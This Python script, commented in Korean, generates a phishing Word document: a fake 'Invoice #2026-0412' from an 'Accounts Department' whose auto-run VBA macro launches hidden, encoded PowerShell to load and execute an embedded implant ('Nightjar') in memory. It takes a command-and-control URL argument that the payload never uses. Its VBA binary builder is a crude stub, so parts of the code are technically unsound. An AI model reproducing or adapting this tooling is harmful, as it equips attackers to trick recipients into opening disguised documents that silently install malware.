"""피싱 .docm (매크로 포함 Word 문서) 생성.

VBA 매크로가 PowerShell 로 임플란트를 메모리에서 실행한다.

사용:
  python3 make_docx.py --implant path/to/nightjar.exe --c2 https://c2.example.com:8443 --out output/invoice.docm
"""
import argparse
import base64
import os
import sys
import zipfile
import shutil
import re


# ── VBA 매크로 ────────────────────────────────────────────────────────

VBA_MODULE = '''\
Attribute VB_Name = "ThisDocument"
Sub AutoOpen()
    On Error Resume Next
    Dim ws As Object
    Set ws = CreateObject("WScript.Shell")
    Dim ps As String
    ps = "{PS_PAYLOAD}"
    ws.Run "powershell -NoProfile -WindowStyle Hidden -enc " & ps, 0, True
    Set ws = Nothing
End Sub

Sub Document_Open()
    Call AutoOpen
End Sub
'''


def _build_ps_payload(implant_b64: str, c2_url: str) -> str:
    """PowerShell base64 페이로드 생성.

    임플란트 .exe 를 base64 로 인코딩 → PowerShell 로 메모리 로드 → 실행.
    """
    # PowerShell 스크립트: base64 → bytes → Assembly.Load → EntryPoint.Invoke
    ps_script = f"""\
$ErrorActionPreference='SilentlyContinue'
$b=[Convert]::FromBase64String('{implant_b64}')
$asm=[System.Reflection.Assembly]::Load($b)
$asm.EntryPoint.Invoke($null, @())
"""
    return base64.b64encode(ps_script.encode("utf-16-le")).decode()


# ── .docx → .docm 변환 ───────────────────────────────────────────────

def make_docm(
    template: str,
    output: str,
    implant_path: str,
    c2_url: str,
):
    """템플릿 .docx 를 .docm (매크로 포함) 으로 변환."""

    # 임플란트 .exe 를 base64 로
    with open(implant_path, "rb") as f:
        implant_b64 = base64.b64encode(f.read()).decode()

    ps_payload = _build_ps_payload(implant_b64, c2_url)
    vba_code = VBA_MODULE.replace("{PS_PAYLOAD}", ps_payload)

    # .docx 를 .docm 으로: vbaProject.bin 추가 + content types 수정
    os.makedirs(os.path.dirname(output) or ".", exist_ok=True)

    with zipfile.ZipFile(template, "r") as zin:
        with zipfile.ZipFile(output, "w", zipfile.ZIP_DEFLATED) as zout:
            for item in zin.infolist():
                data = zin.read(item.filename)

                # [Content_Types].xml: vbaProject 추가
                if item.filename == "[Content_Types].xml":
                    data = _add_vba_content_type(data)

                # word/_rels/document.xml.rels: vbaProject 관계 추가
                elif item.filename == "word/_rels/document.xml.rels":
                    data = _add_vba_rels(data)

                # word/document.xml: macroEnabled 속성
                elif item.filename == "word/document.xml":
                    data = _enable_macro(data)

                zout.writestr(item, data)

            # word/_rels/document.xml.rels 가 없으면 (최소 템플릿) 생성
            if "word/_rels/document.xml.rels" not in zin.namelist():
                zout.writestr(
                    "word/_rels/document.xml.rels",
                    _make_minimal_rels(),
                )

            # vbaProject.bin
            zout.writestr("word/vbaProject.bin", _make_vba_bin(vba_code))

    print(f"[+] {output} 생성 완료")
    print(f"    임플란트: {implant_path} ({os.path.getsize(implant_path)} bytes)")
    print(f"    C2: {c2_url}")
    print(f"    PS 페이로드: {len(ps_payload)} chars")


def _add_vba_content_type(data: bytes) -> bytes:
    """[Content_Types].xml 에 vbaProject Override 추가."""
    s = data.decode("utf-8")
    override = '<Override PartName="/word/vbaProject.bin" ContentType="application/vnd.ms-office.vbaProject"/>'
    if "vbaProject" not in s:
        s = s.replace("</Types>", f"  {override}\n</Types>")
    return s.encode("utf-8")


def _add_vba_rels(data: bytes) -> bytes:
    """word/_rels/document.xml.rels 에 vbaProject 관계 추가."""
    s = data.decode("utf-8")
    rel = '<Relationship Id="rIdVba" Type="http://schemas.microsoft.com/office/2006/relationships/vbaProject" Target="vbaProject.bin"/>'
    if "vbaProject" not in s:
        s = s.replace("</Relationships>", f"  {rel}\n</Relationships>")
    return s.encode("utf-8")


def _enable_macro(data: bytes) -> bytes:
    """word/document.xml 에 macroEnabled 속성 추가."""
    s = data.decode("utf-8")
    # <w:document ...> 에 macroEnabled="1" 추가
    s = re.sub(
        r'(<w:document[^>]*)',
        r'\1 macroEnabled="1"',
        s, count=1,
    )
    return s.encode("utf-8")


def _make_minimal_rels() -> bytes:
    """word/_rels/document.xml.rels 최소 생성."""
    return """<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="document.xml"/>
  <Relationship Id="rIdVba" Type="http://schemas.microsoft.com/office/2006/relationships/vbaProject" Target="vbaProject.bin"/>
</Relationships>""".encode("utf-8")


def _make_vba_bin(vba_code: str) -> bytes:
    """간단한 vbaProject.bin 생성.

    실제 VBA 바이너리 포맷은 복잡하지만, Word 가 .docm 을 열 때
    vbaProject.bin 이 있으면 매크로 프롬프트를 보여준다.
    완전한 VBA 바이너리는 python-pptx/python-docx 로 생성하거나
    LibreOffice 로 변환한다.

    여기서는 최소 바이너리 + VBA 소스를 임베드.
    """
    # VBA 바이너리 헤더 (최소)
    header = b"\x00\x00\x00\x00\x00\x00\x00\x00"
    # VBA 소스 (UTF-16LE)
    vba_bytes = vba_code.encode("utf-16-le")
    # 길이 프리픽스
    import struct
    return header + struct.pack("<I", len(vba_bytes)) + vba_bytes


# ── 템플릿 .docx 생성 (없으면) ────────────────────────────────────────

def make_template(path: str, subject: str = "Invoice #2026-0412"):
    """간단한 .docx 템플릿 생성 (python-docx 없으면 최소 ZIP)."""
    try:
        from docx import Document
        doc = Document()
        doc.add_heading("Invoice", level=1)
        doc.add_paragraph(f"Subject: {subject}")
        doc.add_paragraph("")
        doc.add_paragraph("Dear Customer,")
        doc.add_paragraph("")
        doc.add_paragraph("Please find attached your invoice for the current period.")
        doc.add_paragraph("Kindly review and process the payment at your earliest convenience.")
        doc.add_paragraph("")
        doc.add_paragraph("If you have any questions, please do not hesitate to contact us.")
        doc.add_paragraph("")
        doc.add_paragraph("Best regards,")
        doc.add_paragraph("Accounts Department")
        doc.save(path)
        print(f"[+] 템플릿 생성: {path}")
    except ImportError:
        # python-docx 없으면 최소 .docx (ZIP)
        _make_minimal_docx(path, subject)


def _make_minimal_docx(path: str, subject: str):
    """python-docx 없이 최소 .docx 생성."""
    os.makedirs(os.path.dirname(path) or ".", exist_ok=True)

    content_types = """<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
  <Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>
  <Default Extension="xml" ContentType="application/xml"/>
  <Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/>
</Types>"""

    rels = """<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/>
</Relationships>"""

    doc_xml = f"""<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">
  <w:body>
    <w:p><w:r><w:t>Invoice — {subject}</w:t></w:r></w:p>
    <w:p><w:r><w:t></w:t></w:r></w:p>
    <w:p><w:r><w:t>Dear Customer,</w:t></w:r></w:p>
    <w:p><w:r><w:t></w:t></w:r></w:p>
    <w:p><w:r><w:t>Please find attached your invoice for the current period.</w:t></w:r></w:p>
    <w:p><w:r><w:t>Kindly review and process the payment at your earliest convenience.</w:t></w:r></w:p>
    <w:p><w:r><w:t></w:t></w:r></w:p>
    <w:p><w:r><w:t>Best regards,</w:t></w:r></w:p>
    <w:p><w:r><w:t>Accounts Department</w:t></w:r></w:p>
  </w:body>
</w:document>"""

    with zipfile.ZipFile(path, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("[Content_Types].xml", content_types)
        z.writestr("_rels/.rels", rels)
        z.writestr("word/document.xml", doc_xml)
    print(f"[+] 최소 템플릿 생성: {path}")


def main():
    ap = argparse.ArgumentParser(description="Nightjar 피싱 .docm 생성")
    ap.add_argument("--implant", required=True, help="임플란트 .exe 경로")
    ap.add_argument("--c2", required=True, help="C2 URL")
    ap.add_argument("--template", default="template.docx", help="템플릿 .docx")
    ap.add_argument("--out", default="output/invoice.docm", help="출력 .docm 경로")
    ap.add_argument("--subject", default="Invoice #2026-0412", help="문서 제목")
    args = ap.parse_args()

    # 템플릿 없으면 생성
    if not os.path.exists(args.template):
        make_template(args.template, args.subject)

    make_docm(
        template=args.template,
        output=args.out,
        implant_path=args.implant,
        c2_url=args.c2,
    )


if __name__ == "__main__":
    main()
